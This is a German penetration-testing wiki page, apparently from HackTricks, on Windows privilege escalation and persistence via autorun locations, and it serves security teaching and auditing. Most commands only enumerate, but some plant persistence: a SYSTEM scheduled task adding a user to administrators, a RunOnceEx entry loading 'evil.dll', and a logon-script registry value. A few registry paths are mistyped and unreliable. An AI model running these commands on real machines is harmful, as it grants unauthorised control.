# <span class="translation-source-anchor" id="privilege-escalation-with-autoruns"></span>Privilegeausweitung mit Autoruns

{{#include ../../banners/hacktricks-training.md}}



## WMIC

**Wmic** kann verwendet werden, um Programme beim **Start** auszuführen. Mit folgendem Befehl lässt sich anzeigen, welche Binärdateien für die Ausführung beim Start konfiguriert sind:

```bash
wmic startup get caption,command 2>nul & ^
Get-CimInstance Win32_StartupCommand | select Name, command, Location, User | fl
```

## <span class="translation-source-anchor" id="scheduled-tasks"></span>Geplante Aufgaben

**Aufgaben** können so geplant werden, dass sie mit einer **bestimmten Häufigkeit** ausgeführt werden. Mit den folgenden Befehlen sehen Sie, welche Binärdateien für die Ausführung geplant sind:

```bash
schtasks /query /fo TABLE /nh | findstr /v /i "disable deshab"
schtasks /query /fo LIST 2>nul | findstr TaskName
schtasks /query /fo LIST /v > schtasks.txt; cat schtasks.txt | grep "SYSTEM\|Task To Run" | grep -B 1 SYSTEM
Get-ScheduledTask | where {$_.TaskPath -notlike "\Microsoft*"} | ft TaskName,TaskPath,State

#Requires an elevated caller to register a task as SYSTEM
#You can also write that content on a bat file that is being executed by a scheduled task
schtasks /Create /RU "SYSTEM" /SC ONLOGON /TN "SchedPE" /TR "cmd /c net localgroup administrators user /add"
```

Eine mit `/sc ONLOGON /rl HIGHEST` erstellte Aufgabe fordert die höchste **für ihren registrierten Prinzipal verfügbare** Ausführungsstufe an; der Schalter allein ändert weder diesen Prinzipal noch umgeht er die UAC. Ein Prozess mit geringen Berechtigungen kann keine Aufgabe mit der höchsten Ausführungsstufe registrieren oder SYSTEM als Aufgabenidentität festlegen. Betrachten Sie das obige Beispiel als Aktion für einen bereits erhöhten Prozess und nicht als Weg von einem Standardbenutzer zu SYSTEM.<sup>[[8]](#references)</sup>

Eine aktivierte Aufgabe, die als SYSTEM ausgeführt wird, sollte überprüft werden, selbst wenn ihre Aufgabendefinition und Aktionsdatei geschützt sind. [Der Aufgabenplanungsdienst benötigt Ausführungsberechtigungen für die Aufgabe, um sie bei Bedarf auszuführen](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks). Wenn ein Benutzer mit geringen Berechtigungen über diese Berechtigung verfügt, überprüfen Sie die genaue Aktion, insbesondere PowerShell-Skripte, die Active-Directory-ACLs ändern oder Kontoschutzeinstellungen zurücksetzen. Überprüfen Sie die Einstellung `AllowDemandStart` der Aufgabe sowie Eingaben und Auswirkungen des Skripts; die Berechtigung, eine festgelegte Aufgabe zu starten, bedeutet allein nicht, dass beliebiger Code ausgeführt werden kann.

## <span class="translation-source-anchor" id="folders"></span>Ordner

Alle Binärdateien in den **Autostartordnern werden beim Start ausgeführt**. Die üblichen Autostartordner sind die im Folgenden aufgeführten; der Autostartordner ist jedoch in der Registrierung angegeben. [Hier erfahren Sie, wo.](privilege-escalation-with-autorun-binaries.md#startup-path)

```bash
dir /b "C:\Documents and Settings\All Users\Start Menu\Programs\Startup" 2>nul
dir /b "C:\Documents and Settings\%username%\Start Menu\Programs\Startup" 2>nul
dir /b "%programdata%\Microsoft\Windows\Start Menu\Programs\Startup" 2>nul
dir /b "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup" 2>nul
Get-ChildItem "C:\Users\All Users\Start Menu\Programs\Startup"
Get-ChildItem "C:\Users\$env:USERNAME\Start Menu\Programs\Startup"
```

Ein Autostarteintrag eines Benutzers mit höheren Berechtigungen kann ein geschütztes Skript starten, das wiederholt Dateien aus einem Verzeichnis öffnet, in das ein anderer Benutzer schreiben kann. Überprüfen Sie die **tatsächliche Anmeldeidentität** des Eintrags, das Eingabeverzeichnis des Skripts und dessen ACLs sowie die genaue Aktion, bevor Sie dieses Verzeichnis als Weg zur Rechteausweitung betrachten. Insbesondere [`hh.exe` öffnet kompilierte HTML-Hilfedateien (`.chm`](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/htmlhelp/about-the-html-help-executable-program); ein Skript, das vom Aufrufer bereitgestellte Dateien an dieses Programm übergibt, überschreitet eine Vertrauensgrenze für Inhalte, selbst wenn es den Dateinamen oder die ersten Bytes überprüft. [Richtlinien für HTML Help können ausführbare Verknüpfungen einschränken](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/htmlhelp/system-policies-for-shortcut-and-winhelp-commands); überprüfen Sie daher die installierte Richtlinie und das Verhalten der erreichbaren Inhalte. Eine `.chm`-Dateiendung oder bestimmte Magic Bytes allein belegen nicht, dass Code mit höheren Berechtigungen ausgeführt wird. Überprüfen Sie den Autorun-Eintrag, die Befehlszeile des Prozesses und die Pfadberechtigungen, ohne die nicht vertrauenswürdige Datei während der Bestandsaufnahme zu öffnen.

Dieselbe Inhaltsgrenze besteht, wenn eine Person mit höheren Berechtigungen eine `.chm`-Datei aus einem Dokumentationsordner **manuell öffnet** , die ein anderer Benutzer ersetzen kann. Überprüfen Sie die Schreibberechtigungen für die genaue Datei und das übergeordnete Verzeichnis, die tatsächliche Identität des Betrachters und das Öffnungsereignis sowie die wirksame HTML-Help-Richtlinie. Ein beschreibbarer Ordner oder die Bitte, Dokumentation zu überprüfen, belegt nicht, dass die Identität mit höheren Berechtigungen vom Angreifer kontrollierte Inhalte geöffnet hat.

> **Zur Info**: *Path-Traversal* -Schwachstellen beim Entpacken von Archiven (wie die vor WinRAR 7.13 ausgenutzte Schwachstelle – CVE-2025-8088) können dazu verwendet werden, **Nutzlasten beim Dekomprimieren direkt in diesen Autostartordnern abzulegen**, was bei der nächsten Benutzeranmeldung zur Ausführung von Code führt. Eine ausführliche Beschreibung dieser Technik finden Sie hier:


{{#ref}}
../../generic-hacking/archive-extraction-path-traversal.md
{{#endref}}



## <span class="translation-source-anchor" id="registry"></span>Registrierung

> [!TIP]
> [Hinweis ab hier](https://answers.microsoft.com/en-us/windows/forum/all/delete-registry-key/d425ae37-9dcc-4867-b49c-723dcd15147f): Der Registrierungseintrag **Wow6432Node** zeigt an, dass Sie eine 64-Bit-Version von Windows verwenden. Das Betriebssystem verwendet diesen Schlüssel, um eine separate Ansicht von HKEY_LOCAL_MACHINE\SOFTWARE für 32-Bit-Anwendungen anzuzeigen, die auf 64-Bit-Versionen von Windows ausgeführt werden.

### <span class="translation-source-anchor" id="runs"></span>Ausführen

**Allgemein bekannte** AutoRun-Registrierungsschlüssel:

- `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`
- `HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run`
- `HKCU\Software\Wow6432Npde\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run`
- `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Runonce`
- `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunonceEx`

Die Registrierungsschlüssel **Run** und **RunOnce** dienen dazu, Programme bei jeder Anmeldung eines Benutzers am System automatisch auszuführen. Die Länge der Befehlszeile, die als Datenwert eines Schlüssels festgelegt wird, ist auf 260 Zeichen begrenzt.<sup>[[2]](#references)</sup>

**Dienststarts** (steuern den automatischen Start von Diensten beim Hochfahren):

- `HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices`
- `HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices`

**RunOnceEx:**

- `HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnceEx`
- `HKEY_LOCAL_MACHINE\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnceEx`

Unter Windows Vista und späteren Versionen werden die Registrierungsschlüssel **Run** und **RunOnce** nicht automatisch erstellt. Einträge in diesen Schlüsseln können Programme entweder direkt starten oder als Abhängigkeiten angeben. Um beispielsweise beim Anmelden eine DLL-Datei zu laden, kann man den Registrierungsschlüssel **RunOnceEx** zusammen mit einem „Depend“-Schlüssel verwenden. Dies wird veranschaulicht, indem ein Registrierungseintrag hinzugefügt wird, der beim Systemstart „C:\temp\evil.dll“ ausführt:<sup>[[2]](#references)</sup>

```
reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnceEx\\0001\\Depend /v 1 /d "C:\\temp\\evil.dll"
```

> [!TIP]
> **Exploit 1**: Wenn Sie in einen der genannten Registrierungsschlüssel unter **HKLM** schreiben können, können Sie Ihre Berechtigungen erhöhen, sobald sich ein anderer Benutzer anmeldet.

> [!TIP]
> **Exploit 2**: Wenn Sie eine der in den Registrierungsschlüsseln unter **HKLM** angegebenen Binärdateien überschreiben können, können Sie diese mit einer Hintertür versehen, die bei der Anmeldung eines anderen Benutzers ausgeführt wird, und so Ihre Berechtigungen erhöhen.

```bash
#CMD
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunE

reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices
reg query HKCU\Software\Wow5432Node\Microsoft\Windows\CurrentVersion\RunServices

reg query HKLM\Software\Microsoft\Windows\RunOnceEx
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\RunOnceEx
reg query HKCU\Software\Microsoft\Windows\RunOnceEx
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\RunOnceEx

#PowerShell
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunE'

Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices'

Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\RunOnceEx'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\RunOnceEx'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\RunOnceEx'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\RunOnceEx'
```

### <span class="translation-source-anchor" id="startup-path"></span>Autostartpfad

- `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders`
- `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders`
- `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders`

Verknüpfungen im Ordner **Startup** starten beim Anmelden eines Benutzers oder beim Neustart des Systems automatisch Dienste oder Anwendungen. Der Speicherort des Ordners **Startup** ist in der Registrierung sowohl für den Geltungsbereich **Local Machine** als auch für **Current User** festgelegt. Das bedeutet, dass jede Verknüpfung, die zu diesen festgelegten **Startup** -Speicherorten hinzugefügt wird, dafür sorgt, dass der verknüpfte Dienst oder das Programm nach der Anmeldung oder dem Neustart gestartet wird, wodurch sich Programme ganz einfach für die automatische Ausführung einplanen lassen.<sup>[[1]](#references)[[2]](#references)</sup>

> [!TIP]
> Wenn Sie einen beliebigen \[User]-Shell-Folder unter **HKLM** überschreiben können, können Sie ihn auf einen von Ihnen kontrollierten Ordner verweisen lassen und dort eine Hintertür ablegen, die bei jeder Systemanmeldung eines Benutzers ausgeführt wird und Ihre Berechtigungen erhöht.

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v "Common Startup"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders" /v "Common Startup"
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders" /v "Common Startup"
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v "Common Startup"

Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders' -Name "Common Startup"
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders' -Name "Common Startup"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders' -Name "Common Startup"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders' -Name "Common Startup"
```

### UserInitMprLogonScript

- `HKCU\Environment\UserInitMprLogonScript`

Dieser benutzerspezifische Registrierungswert kann auf ein Skript oder einen Befehl verweisen, das bzw. der ausgeführt wird, wenn sich der betreffende Benutzer anmeldet. Es handelt sich hauptsächlich um ein **Persistenz** -Primitive, da es nur im Kontext des betroffenen Benutzers ausgeführt wird. Dennoch sollte es bei Überprüfungen nach der Ausnutzung und von Autostarts berücksichtigt werden.<sup>[[3]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Wenn Sie diesen Wert für den aktuellen Benutzer schreiben können, können Sie die Ausführung bei der nächsten interaktiven Anmeldung erneut auslösen, ohne Administratorrechte zu benötigen. Wenn Sie ihn für die Hive eines anderen Benutzers schreiben können, können Sie möglicherweise Code ausführen, wenn sich dieser Benutzer anmeldet.

```bash
reg query "HKCU\Environment" /v "UserInitMprLogonScript"
reg add "HKCU\Environment" /v "UserInitMprLogonScript" /t REG_SZ /d "C:\Users\Public\logon.bat" /f
reg delete "HKCU\Environment" /v "UserInitMprLogonScript" /f

Get-ItemProperty -Path 'Registry::HKCU\Environment' -Name "UserInitMprLogonScript"
Set-ItemProperty -Path 'Registry::HKCU\Environment' -Name "UserInitMprLogonScript" -Value 'C:\Users\Public\logon.bat'
Remove-ItemProperty -Path 'Registry::HKCU\Environment' -Name "UserInitMprLogonScript"
```

Notes:

- Verwenden Sie vorzugsweise vollständige Pfade zu `.bat`-, `.cmd`-, `.ps1`- oder anderen Launcher-Dateien, auf die der Zielbenutzer bereits lesend zugreifen kann.
- Dies bleibt bis zum Entfernen des Werts auch nach Abmeldung oder Neustart bestehen.
- Im Gegensatz zu `HKLM\...\Run` gewährt dies für sich genommen **keine** Rechteerweiterung; es handelt sich um Persistenz im Benutzerbereich.

### <span class="translation-source-anchor" id="winlogon-keys"></span>Winlogon-Schlüssel

`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`

Typischerweise ist der Schlüssel **Userinit** auf **userinit.exe** gesetzt. Wird dieser Schlüssel jedoch geändert, wird die angegebene ausführbare Datei bei der Benutzeranmeldung ebenfalls von **Winlogon** gestartet. Ebenso soll der Schlüssel **Shell** auf **explorer.exe** verweisen, der Standard-Shell von Windows.<sup>[[1]](#references)</sup>

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Userinit"
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Shell"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name "Userinit"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name "Shell"
```

> [!TIP]
> Wenn Sie den Registrierungswert oder die Binärdatei überschreiben können, können Sie Ihre Berechtigungen erweitern.

### <span class="translation-source-anchor" id="policy-settings"></span>Richtlinieneinstellungen

- `HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer`

Überprüfen Sie den Schlüssel **Run** .

```bash
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v "Run"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v "Run"
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' -Name "Run"
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' -Name "Run"
```

### AlternateShell

### <span class="translation-source-anchor" id="changing-the-safe-mode-command-prompt"></span>Ändern der Eingabeaufforderung im abgesicherten Modus

In der Windows-Registrierung unter `HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot` befindet sich ein **`AlternateShell`** -Wert, der standardmäßig auf `cmd.exe` gesetzt ist. Das bedeutet: Wenn Sie beim Start „Abgesicherter Modus mit Eingabeaufforderung“ auswählen (durch Drücken von F8), wird `cmd.exe` verwendet. Es ist jedoch möglich, den Computer so einzurichten, dass er automatisch in diesem Modus startet, ohne dass Sie F8 drücken und ihn manuell auswählen müssen.

Schritte zum Erstellen einer Startoption für den automatischen Start im „Abgesicherten Modus mit Eingabeaufforderung“:<sup>[[5]](#references)</sup>

1. Ändern Sie die Attribute der Datei `boot.ini`, um die Kennzeichnungen „Schreibgeschützt“, „System“ und „Ausgeblendet“ zu entfernen: `attrib c:\boot.ini -r -s -h`
2. Öffnen Sie `boot.ini` zum Bearbeiten.
3. Fügen Sie eine Zeile wie diese ein: `multi(0)disk(0)rdisk(0)partition(1)\WINDOWS="Microsoft Windows XP Professional" /fastdetect /SAFEBOOT:MINIMAL(ALTERNATESHELL)`
4. Speichern Sie die Änderungen an `boot.ini`.
5. Stellen Sie die ursprünglichen Dateiattribute wieder her: `attrib c:\boot.ini +r +s +h`

- **Exploit 1:** Durch Ändern des Registrierungsschlüssels **AlternateShell** lässt sich eine benutzerdefinierte Eingabeaufforderung einrichten, möglicherweise für unbefugten Zugriff.
- **Exploit 2 (PATH-Schreibberechtigungen):** Schreibberechtigungen für einen beliebigen Teil der Systemvariablen **PATH** , insbesondere vor `C:\Windows\system32`, ermöglichen die Ausführung einer benutzerdefinierten `cmd.exe`, die beim Start des Systems im abgesicherten Modus als Hintertür dienen könnte.
- **Exploit 3 (Schreibberechtigungen für PATH und boot.ini):** Schreibzugriff auf `boot.ini` ermöglicht den automatischen Start im abgesicherten Modus und erleichtert so den unbefugten Zugriff beim nächsten Neustart.

Verwenden Sie zum Überprüfen der aktuellen Einstellung von **AlternateShell** diese Befehle:

```bash
reg query HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot /v AlternateShell
Get-ItemProperty -Path 'Registry::HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot' -Name 'AlternateShell'
```

### <span class="translation-source-anchor" id="installed-component"></span>Installierte Komponente

Active Setup ist eine Windows-Funktion, die **ausgeführt wird, bevor die Desktopumgebung vollständig geladen ist**. Sie priorisiert die Ausführung bestimmter Befehle, die abgeschlossen sein müssen, bevor die Benutzeranmeldung fortgesetzt wird. Dieser Vorgang findet statt, bevor andere Starteinträge, etwa in den Registrierungsabschnitten „Run“ oder „RunOnce“, ausgelöst werden.

Active Setup wird über die folgenden Registrierungsschlüssel verwaltet:

- `HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components`
- `HKLM\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components`
- `HKCU\SOFTWARE\Microsoft\Active Setup\Installed Components`
- `HKCU\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components`

Innerhalb dieser Schlüssel gibt es verschiedene Unterschlüssel, die jeweils einer bestimmten Komponente entsprechen. Besonders relevante Schlüsselwerte sind:

- **IstInstalliert:**
  - `0` bedeutet, dass der Befehl der Komponente nicht ausgeführt wird.
  - `1` bedeutet, dass der Befehl für jeden Benutzer einmal ausgeführt wird. Dies ist das Standardverhalten, wenn der Wert `IsInstalled` fehlt.
- **StubPath:** Legt den von Active Setup auszuführenden Befehl fest. Dabei kann es sich um eine beliebige gültige Befehlszeile handeln, beispielsweise zum Starten von `notepad`.

**Sicherheitshinweise:**

- Das Ändern eines Schlüssels oder das Schreiben in einen Schlüssel, bei dem **`IsInstalled`** auf `"1"` gesetzt ist und ein bestimmter **`StubPath`** festgelegt wurde, kann zur unbefugten Ausführung von Befehlen führen und möglicherweise eine Rechteausweitung ermöglichen.
- Auch das Ändern der Binärdatei, auf die ein beliebiger Wert **`StubPath`** verweist, kann bei ausreichenden Berechtigungen eine Rechteausweitung ermöglichen.

Mit diesen Befehlen können Sie die **`StubPath`** -Konfigurationen der Active-Setup-Komponenten überprüfen:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components" /s /v StubPath
reg query "HKCU\SOFTWARE\Microsoft\Active Setup\Installed Components" /s /v StubPath
reg query "HKLM\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components" /s /v StubPath
reg query "HKCU\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components" /s /v StubPath
```

### <span class="translation-source-anchor" id="browser-helper-objects"></span>Browserhilfsobjekte

### <span class="translation-source-anchor" id="overview-of-browser-helper-objects-bhos"></span>Überblick über Browserhilfsobjekte (BHOs)

Browserhilfsobjekte (BHOs) sind DLL-Module, die Microsoft Internet Explorer zusätzliche Funktionen hinzufügen. Sie werden bei jedem Start in Internet Explorer und Windows Explorer geladen. Ihre Ausführung kann jedoch durch Festlegen des Schlüssels **NoExplorer** auf 1 blockiert werden, wodurch verhindert wird, dass sie mit Windows-Explorer-Instanzen geladen werden.<sup>[[1]](#references)</sup>

BHOs sind über Internet Explorer 11 mit Windows 10 kompatibel, werden aber von Microsoft Edge, dem Standardbrowser in neueren Windows-Versionen, nicht unterstützt.

Um die auf einem System registrierten BHOs zu untersuchen, können Sie die folgenden Registrierungsschlüssel überprüfen:

- `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects`
- `HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects`

Jedes BHO wird in der Registrierung durch seine **CLSID** dargestellt, die als eindeutiger Bezeichner dient. Ausführliche Informationen zu jeder CLSID finden Sie unter `HKLM\SOFTWARE\Classes\CLSID\{<CLSID>}`.

Zum Abfragen von BHOs in der Registrierung können diese Befehle verwendet werden:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects" /s
reg query "HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects" /s
```

### <span class="translation-source-anchor" id="internet-explorer-extensions"></span>Internet-Explorer-Erweiterungen

- `HKLM\Software\Microsoft\Internet Explorer\Extensions`
- `HKLM\Software\Wow6432Node\Microsoft\Internet Explorer\Extensions`

Beachten Sie, dass die Registrierung für jede DLL einen neuen Registrierungseintrag enthält, der durch die **CLSID** dargestellt wird. Die CLSID-Informationen finden Sie unter `HKLM\SOFTWARE\Classes\CLSID\{<CLSID>}`

### <span class="translation-source-anchor" id="font-drivers"></span>Schriftarttreiber

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers`
- `HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Font Drivers`

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers"
reg query "HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Font Drivers"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers'
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Font Drivers'
```

### <span class="translation-source-anchor" id="open-command"></span>Öffnen-Befehl

- `HKLM\SOFTWARE\Classes\htmlfile\shell\open\command`
- `HKLM\SOFTWARE\Wow6432Node\Classes\htmlfile\shell\open\command`

```bash
reg query "HKLM\SOFTWARE\Classes\htmlfile\shell\open\command" /v ""
reg query "HKLM\SOFTWARE\Wow6432Node\Classes\htmlfile\shell\open\command" /v ""
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Classes\htmlfile\shell\open\command' -Name ""
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Wow6432Node\Classes\htmlfile\shell\open\command' -Name ""
```

### <span class="translation-source-anchor" id="context-menu-com-handlers"></span>COM-Handler für Kontextmenüs

Explorer-Kontextmenühandler sind Shell-Erweiterungen, die unter Schlüsseln wie `HKLM\SOFTWARE\Classes\Directory\shellex\ContextMenuHandlers` und `HKLM\SOFTWARE\Classes\Folder\shellex\ContextMenuHandlers` registriert sind. Der Standardwert eines Handlers oder manchmal sein Schlüsselname ist eine CLSID. Folgen Sie dieser CLSID zu `HKLM\SOFTWARE\Classes\CLSID\{CLSID}\InprocServer32`; der Standardwert benennt die DLL, die beim Aufruf des Handlers geladen wird.

```powershell
reg query "HKLM\SOFTWARE\Classes\Directory\shellex\ContextMenuHandlers" /s
reg query "HKLM\SOFTWARE\Classes\CLSID\{CLSID}\InprocServer32" /ve
Get-Acl 'Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Classes\CLSID\{CLSID}\InprocServer32' |
  Select-Object -ExpandProperty Access
```

Überprüfen Sie sowohl die 32-Bit- als auch die 64-Bit-Registrierungsansicht. `HKCR` führt benutzerbezogene und computerweite Klassenregistrierungen zusammen. Stellen Sie daher fest, welcher zugrunde liegende Schlüssel von einem Prozess aufgelöst wird. Eine Identität mit geringen Berechtigungen, die einen computerweiten `InprocServer32`-Wert ändern kann, kann einen Prozess mit höheren Berechtigungen auf eine andere DLL umleiten. Für eine Rechteausweitung muss dieser Prozess jedoch den Handler aufrufen. Ein beschreibbarer DLL-Pfad kann ein ähnliches Risiko darstellen, selbst wenn der Registrierungswert selbst geschützt ist.

### <span class="translation-source-anchor" id="image-file-execution-options"></span>Optionen zur Ausführung von Image-Dateien

```
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options
HKLM\Software\Microsoft\Wow6432Node\Windows NT\CurrentVersion\Image File Execution Options
```

